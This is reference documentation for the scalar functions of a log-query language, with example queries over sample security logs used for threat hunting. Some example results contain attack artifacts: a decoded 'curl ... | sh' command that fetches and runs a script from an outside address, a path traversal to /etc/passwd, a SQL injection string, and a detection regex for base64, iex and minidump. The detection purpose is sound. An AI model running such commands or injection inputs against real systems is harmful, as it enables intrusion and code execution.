---
title: Scalar functions
description: Transform text, numbers, times, addresses and JSON in eval and where, with the signature, meaning and a tested example of every function.
order: 70
---

# Scalar functions

A scalar function takes the values of one row and returns one value. You use scalar
functions in [`eval`](pipeline.md#eval) to compute a column, in
[`where`](pipeline.md#where) to keep rows, and inside an aggregate such as
`sum(len(userAgent))`. For functions that summarize many rows, see
[Aggregation functions](aggregations.md).

## The shortest example

```trailgrep
_index=cloudtrail eventName=CreateAccessKey
| eval key_type = if(startswith(responseElements.accessKey.accessKeyId, "AKIA"), "long-term", "temporary")
| table userIdentity.userName, requestParameters.userName, key_type
```

```result
userIdentity.userName  requestParameters.userName  key_type
bob                    svc-backup                  long-term
```

## Rules for every function

- **Names are not case-sensitive.** `LOWER(x)` and `lower(x)` are the same.
- **Bad input gives `null`, never an error.** `tonumber("abc")`, `substr(null, 0)` and
  `1 / 0` are all `null`. The one exception is a regular expression that is not valid,
  which is an error.
- **A missing column is `null`.** A comparison with `null` is false. Arithmetic with
  `null` is `null`. `not null` is true.
- **Several values.** When a field has several values, a function sees the first one.
  The functions under [Multiple values](#multiple-values) see all of them.
- **Text is written in quotes.** `"us-east-1"` is text. `us-east-1` without quotes is a
  column named `us` minus other columns.
- **Column names with special characters** go in backticks: `` `interface-id` ``.
- **Truth.** `null`, `false`, `0` and empty text are false. Everything else is true.
- **The largest number.** A number is at most 1.7976931348623157e308, the largest a
  decimal number holds, in a query and in an event. Arithmetic and functions give `null`
  when the result is larger, so `x * x` repeated ends in `null` and not in a longer
  number. Text of more digits than that, such as a key written with 400 digits, is text
  and not a number: `tonumber` gives `null` for it, and it is compared and sorted as
  text.
- **The longest text.** A function gives `null` and not a text of more than 1,048,576
  characters, so `concat(a, a)` repeated ends in `null` and not in a text of any size.
  A text that an event holds may be longer, and a function that does not make it longer
  gives it back: `lower(message)` answers for a message of two million characters, and
  `concat(message, "!")` gives `null` for it. The setting `query_max_value_chars` changes
  the limit. In a search, a text of more than 512 characters that `eval` or `rex` adds
  to an event counts against the memory of the search, and so does what one event's
  expression makes on the way to its value.

Operators, from the one that binds first to the one that binds last:

| Operators | Meaning |
|---|---|
| `-x` | Negative |
| `*`, `/`, `%` | Multiply, divide, remainder. Division by zero is `null`. A division that comes out whole gives a whole number |
| `+`, `-` | Add, subtract. Numbers only. Use `concat` to join text |
| `==`, `=`, `!=`, `<`, `<=`, `>`, `>=` | Compare. `=` and `==` are the same |
| `not` | Negate |
| `and` | Both |
| `or` | Either |

Literals: numbers (`42`, `0.5`, `1e6`), text in double or single quotes, raw text
(`r"C:\Windows"`), `true`, `false`, `null`, and regular expressions between slashes
(`/pattern/i`).

## Text

### `lower(s)`

`s` in lowercase.

### `upper(s)`

`s` in uppercase.

```trailgrep
_index=github action=repo.access | eval low = lower(action), up = upper(visibility) | table action, low, up
```

```result
action       low          up
repo.access  repo.access  PUBLIC
```

### `len(s)`

The number of characters in `s`.

```trailgrep
_index=endpoint | eval length = len(CommandLine) | sort -length | table ComputerName, length | head 2
```

```result
ComputerName  length
WS-BOB-01     97
WS-BOB-01     89
```

### `trim(s)`

`s` without spaces, tabs and newlines at both ends.

```trailgrep
_index=github action=personal_access_token.access_granted
| eval padded = concat("  ", actor, "  "), clean = trim(padded), before = len(padded), after = len(clean)
| table clean, before, after
```

```result
clean    before  after
mallory  11      7
```

### `concat(a, ...)`

The arguments joined into one text. Numbers are written as text. `null` arguments are
skipped.

```trailgrep
_index=network _type=aws:vpcflow action=REJECT
| eval flow = concat(srcaddr, nosuchfield, " -> ", dstaddr, ":", dstport)
| table flow
```

```result
flow
203.0.113.80 -> 10.0.2.8:5432
203.0.113.80 -> 10.0.2.8:3389
203.0.113.80 -> 10.0.2.8:22
```

### `contains(s, sub)`

True when `sub` occurs anywhere in `s`. Case-sensitive.

### `startswith(s, prefix)`

True when `s` begins with `prefix`. Case-sensitive.

### `endswith(s, suffix)`

True when `s` ends with `suffix`. Case-sensitive: `WINWORD.EXE` does not end with `.exe`.

```trailgrep
_index=endpoint
| eval is_exe = endswith(ImageFileName, ".exe"), in_system32 = contains(ImageFileName, "\\System32\\"), unix = startswith(ImageFileName, "/")
| stats count() by is_exe, in_system32, unix
```

```result
is_exe  in_system32  unix   count
false   false        false  1
false   false        true   2
true    true         false  3
```

### `substr(s, start[, length])`

Part of `s`, from the position `start`. The first character is position 0. A negative
`start` counts from the end. Without `length` you get everything to the end.

```trailgrep
_index=cloudtrail eventName=CreateAccessKey
| eval prefix = substr(responseElements.accessKey.accessKeyId, 0, 4), last4 = substr(responseElements.accessKey.accessKeyId, -4)
| table prefix, last4
```

```result
prefix  last4
AKIA    0001
```

### `split(s, sep)`

`s` cut at every `sep`, as a list of values. Read the parts with `mvindex` and `mvcount`.

```trailgrep
_index=github token_scopes:*
| eval scopes = split(token_scopes, ","), first_scope = mvindex(scopes, 0), how_many = mvcount(scopes)
| table token_scopes, scopes, first_scope, how_many
```

```result
token_scopes    scopes                 first_scope  how_many
repo,admin:org  ["repo", "admin:org"]  repo         2
```

### `replace(s, regex, repl)`

`s` with every match of the regular expression replaced by `repl`. In `repl`, `\1` is
the first group.

### `replace_first(s, regex, repl)`

The same, for the first match only.

```trailgrep
_index=network _type=nginx:access status=400
| eval all_gone = replace(request_uri, /\.\.\//, ""), one_gone = replace_first(request_uri, /\.\.\//, "")
| table request_uri, all_gone, one_gone
```

```result
request_uri              all_gone           one_gone
/admin/../../etc/passwd  /admin/etc/passwd  /admin/../etc/passwd
```

### `match(s, regex)`

True when the regular expression matches anywhere in `s`.

```trailgrep
_index=endpoint | where match(CommandLine, /(?i)base64|iex|minidump/) | table ComputerName, UserName
```

```result
ComputerName    UserName
build-runner-7  ci
WS-BOB-01       bob
WS-BOB-01       bob
```

### `extract(s, regex[, group])`

The text that the regular expression captures in `s`: the first group, or the whole match
when the expression has no group. `group` picks another group by number or by name.
`null` when there is no match.

```trailgrep
_index=endpoint CommandLine:http
| eval host = extract(CommandLine, /https?:\/\/([^\/\s]+)/), file = extract(CommandLine, /https?:\/\/[^\/]+\/(?P<file>[^\s"]+)/, "file")
| table ComputerName, host, file
```

```result
ComputerName  host          file
WS-BOB-01     203.0.113.50  stage2.ps1
```

See [Regular expressions and extraction](regex.md).

### `urlencode(s)`

`s` with every character that is not a letter, a digit, `-`, `.`, `_` or `~` written as
`%XX`.

### `urldecode(s)`

`s` with every `%XX` turned back into its character.

```trailgrep
_index=network _type=nginx:access status=500
| eval decoded = urldecode(request_uri), encoded = urlencode("a b&c")
| table decoded, encoded
```

```result
decoded                      encoded
/login?user=admin' OR 1=1--  a%20b%26c
```

### `base64_decode(s)`

`s` decoded from base64, as text. The standard and the URL-safe alphabet both work and
padding is optional. `null` when `s` is not base64. The bytes are read as UTF-8. It does
not decode UTF-16 text, such as PowerShell's `-EncodedCommand`.

```trailgrep
_index=endpoint CommandLine:base64
| eval hidden = base64_decode(extract(CommandLine, /echo (\S+)/))
| table ComputerName, hidden
```

```result
ComputerName    hidden
build-runner-7  curl http://203.0.113.50/a.sh | sh
```

### `sha256(s)`

The SHA-256 hash of the text `s`, in hexadecimal.

### `md5(s)`

The MD5 hash of the text `s`, in hexadecimal.

```trailgrep
_index=okta eventType=system.api_token.create
| eval pseudonym = substr(sha256(actor.alternateId), 0, 12), short = substr(md5(actor.alternateId), 0, 8)
| table pseudonym, short
```

```result
pseudonym     short
405340cd9ac9  dac5c032
```

### `entropy(s)`

How random `s` looks: the Shannon entropy in bits per character. Ordinary words are
around 2 to 3.5. Random-looking names are higher.

```trailgrep
_index=network _type=aws:route53resolver
| eval label = mvindex(split(query_name, "."), 0), randomness = round(entropy(label), 2)
| sort -randomness
| table label, randomness
```

```result
label                 randomness
c8w2e6r0t4y9u3i7o1p5  4.32
a9f3k2q8z7x1m5v0b4n6  4.32
does-not-exist        3.09
cdn-assets            2.85
updates               2.81
```

### `tostring(x)`

`x` as text: `200` becomes `"200"`, `true` becomes `"true"`.

```trailgrep
_index=network _type=nginx:access status>=500
| eval code = tostring(status), digits = len(tostring(status)), family = concat(substr(tostring(status), 0, 1), "xx")
| table code, digits, family
```

```result
code  digits  family
500   3       5xx
```

## Number

### `tonumber(x)`

`x` as a number. Text such as `"42"`, `"-1.5"` and `"1e3"` is read as a number. Anything
else is `null`.

```trailgrep
_index=cloudtrail eventName=PutObject
| eval build = tonumber(extract(requestParameters.key, /(\d+)/)), next_build = build + 1, bad = tonumber("n/a")
| table requestParameters.key, build, next_build, bad
```

```result
requestParameters.key  build  next_build  bad
build/1042.zip         1042   1043        null
```

### `round(x[, n])`

`x` rounded to `n` decimals, or to a whole number without `n`. Halves round away from
zero: `round(2.5)` is `3`. A negative `n` rounds to tens, hundreds and so on.

### `floor(x)`

The largest whole number that is not above `x`.

### `ceil(x)`

The smallest whole number that is not below `x`.

### `abs(x)`

`x` without its sign.

```trailgrep
_index=network _type=aws:vpcflow bytes>1000
| eval kb = bytes / 1024, rounded = round(kb, 1), down = floor(kb), up = ceil(kb), hundreds = round(kb, -2), gap = abs(srcport - dstport)
| table bytes, rounded, down, up, hundreds, gap
```

```result
bytes    rounded  down  up    hundreds  gap
96000    93.8     93    94    100       43768
5800000  5664.1   5664  5665  5700      48710
4200     4.1      4     5     0         48709
```

## Time

Each time function accepts an RFC 3339 text or an epoch number. See
[Time ranges and time functions](time.md) for worked examples.

### `now()`

The current time in epoch seconds.

### `to_epoch(t)`

`t` in epoch seconds. A whole number when `t` has no fraction of a second.

### `strftime(t, format)`

`t` as text in UTC. `format` uses the `strftime` codes: `%Y` year, `%m` month, `%d` day,
`%H` hour, `%M` minute, `%S` second, `%A` weekday name, `%j` day of the year.

### `time_bucket(t, span)`

The start of the time bucket that holds `t`, as RFC 3339. `span` is a duration in quotes,
such as `"5m"`, or a number of seconds.

```trailgrep
_index=cloudtrail eventName=StopLogging
| eval epoch = to_epoch(_time), seconds_ago = now() - epoch, clock = strftime(_time, "%H:%M"), quarter = time_bucket(_time, "15m")
| table epoch, seconds_ago, clock, quarter
```

```result
epoch       seconds_ago  clock  quarter
1797757665  53535        09:07  2026-12-20T09:00:00Z
```

## Address

### `cidrmatch(cidr, ip)`

True when the address `ip` is inside the network `cidr`. IPv4 and IPv6. False when `ip`
is not an address. The network comes first.

### `is_private_ip(ip)`

True when `ip` is in a private or local range: `10.0.0.0/8`, `172.16.0.0/12`,
`192.168.0.0/16`, loopback, link-local and carrier-grade NAT (`100.64.0.0/10`), and the
IPv6 loopback, unique-local and link-local ranges. False when `ip` is not an address.

```trailgrep
_index=network _type=aws:vpcflow
| eval internal_source = is_private_ip(srcaddr), to_db_subnet = cidrmatch("10.0.2.0/24", dstaddr)
| stats count() as flows by internal_source, to_db_subnet
```

```result
internal_source  to_db_subnet  flows
false            true          3
true             false         3
true             true          1
```

## Conditional

### `if(condition, then, else)`

`then` when the condition is true, `else` when it is not. Only the chosen side is
computed.

```trailgrep
_index=cloudtrail eventName=ConsoleLogin
| eval mfa = if(additionalEventData.MFAUsed == "Yes", "with MFA", "no MFA")
| stats count() by mfa, responseElements.ConsoleLogin
```

```result
mfa       responseElements.ConsoleLogin  count
no MFA    Failure                        3
no MFA    Success                        1
with MFA  Success                        2
```

### `case(condition1, value1, ..., [default])`

The value that follows the first true condition. A last argument without a condition is
the default. Without a default, `null` when no condition is true.

```trailgrep
_index=network _type=aws:vpcflow
| eval service = case(dstport == 22, "ssh", dstport == 3389, "rdp", dstport == 443, "https", dstport == 5432, "postgres", "other")
| stats count() as flows by service, action
```

```result
service   action  flows
https     ACCEPT  2
other     ACCEPT  1
postgres  ACCEPT  1
postgres  REJECT  1
rdp       REJECT  1
ssh       REJECT  1
```

### `coalesce(a, ...)`

The first argument that is not `null`.

```trailgrep
_index=cloudtrail eventName=ConsoleLogin
| eval who = coalesce(userIdentity.userName, userIdentity.type)
| stats count() by who
```

```result
who    count
Root   1
alice  1
bob    4
```

### `isnull(x)`

True when `x` is `null`: the column is missing or the value could not be computed.

```trailgrep
_index=cloudtrail | stats count() as calls by errorCode, eventName | where isnull(errorCode)
```

```result
errorCode  eventName  calls
```

No row comes back: `stats` already left out the events without an `errorCode`. Test for a
missing field before you group:

```trailgrep
_index=cloudtrail | eval failed = not isnull(errorCode) | stats count() as calls by failed
```

```result
failed  calls
false   17
true    2
```

### `in(x, a, b, ...)`

True when `x` equals one of the other arguments.

```trailgrep
_index=network _type=aws:vpcflow
| where in(dstport, 22, 3389) and action == "REJECT"
| table srcaddr, dstaddr, dstport
```

```result
srcaddr       dstaddr   dstport
203.0.113.80  10.0.2.8  3389
203.0.113.80  10.0.2.8  22
```

## JSON

### `json_extract(s, path)`

Reads the text `s` as JSON and returns the value at `path`. The path is keys joined by
dots, and a number is a position in an array, starting at 0. An object or an array comes
back as JSON text. `null` when `s` is not JSON or the path is not there.

Use it for fields that hold JSON as text. Fields that are already structured need no
function: write the path, as in `userIdentity.userName`.

```trailgrep
_index=okta debugContext.debugData.logOnlySecurityData:*
| eval level = json_extract(debugContext.debugData.logOnlySecurityData, "risk.level"),
       new_device = json_extract(debugContext.debugData.logOnlySecurityData, "behaviors.New Device")
| table actor.alternateId, client.geographicalContext.country, level, new_device
```

```result
actor.alternateId  client.geographicalContext.country  level   new_device
alice@example.com  BR                                  MEDIUM  NEGATIVE
bob@example.com    NL                                  HIGH    POSITIVE
```

## Multiple values

A field has several values when the event holds an array there. These three functions see
every value. Every other function sees the first.

### `mvcount(f)`

How many values the field has. `0` when it has none.

### `mvjoin(f, sep)`

All values joined into one text with `sep` between them.

### `mvindex(f, i)`

The value at position `i`. The first is 0, and `-1` is the last.

```trailgrep
_index=cloudtrail eventName=PutObject
| eval how_many = mvcount(resources.ARN), all_arns = mvjoin(resources.type, " + "), last_arn = mvindex(resources.ARN, -1)
| table how_many, all_arns, last_arn
```

```result
how_many  all_arns                           last_arn
2         AWS::S3::Object + AWS::S3::Bucket  arn:aws:s3:::example-artifacts
```

They also work on the lists that `values()` and `split()` produce:

```trailgrep
_index=cloudtrail sourceIPAddress=203.0.113.50
| stats values(eventName) as actions by userIdentity.userName
| eval how_many = mvcount(actions), summary = mvjoin(actions, ", ")
| table userIdentity.userName, how_many, summary
```

```result
userIdentity.userName  how_many  summary
bob                    5         AttachUserPolicy, ConsoleLogin, CreateAccessKey, PutBucketPolicy, StopLogging
svc-backup             1         GetObject
```

## Tables

### `toscalar(table[, column])`

One value from a table: the first column of its first row, or the named column. The table
is a subquery in double braces, a `let` table or a lookup table. `null` when the table is
empty. See [Joins, subqueries and let](joins.md#one-value-from-a-subquery-toscalar).

```trailgrep
_index=cloudtrail
| stats count() as calls by userIdentity.userName
| eval share = round(100 * calls / toscalar({{ _index=cloudtrail userIdentity.userName:* | count }}), 1)
```

```result
userIdentity.userName  calls  share
alice                  1      7.1
bob                    8      57.1
carol                  3      21.4
svc-backup             2      14.3
```

## Dotted names

Some functions have a second, dotted name. Both names do the same thing.

| Alias | Same as |
|---|---|
| `math.abs(x)` | `abs(x)` |
| `math.ceil(x)` | `ceil(x)` |
| `math.floor(x)` | `floor(x)` |
| `math.round(x)` | `round(x)` |
| `num.parse(x)` | `tonumber(x)` |
| `num.to_str(x)` | `tostring(x)` |
| `regex.is_match(s, regex)` | `match(s, regex)` |
| `regex.extract(s, regex)` | `extract(s, regex)` |
| `regex.replace(s, regex, repl)` | `replace_first(s, regex, repl)`: the first match only |
| `regex.replace_all(s, regex, repl)` | `replace(s, regex, repl)` |
| `str.concat(a, ...)` | `concat(a, ...)` |
| `str.uriencode(s)` | `urlencode(s)` |
| `arr.join(f, sep)` | `mvjoin(f, sep)` |

```trailgrep
_index=network _type=nginx:access status=500
| eval seconds = math.round(request_time, 1), agent = str.concat(http_user_agent, " (", num.to_str(status), ")")
| table seconds, agent
```

```result
seconds  agent
1.9      sqlmap/1.8 (500)
```

## Related pages

- [The pipeline and its stages](pipeline.md)
- [Aggregation functions](aggregations.md)
- [Regular expressions and extraction](regex.md)
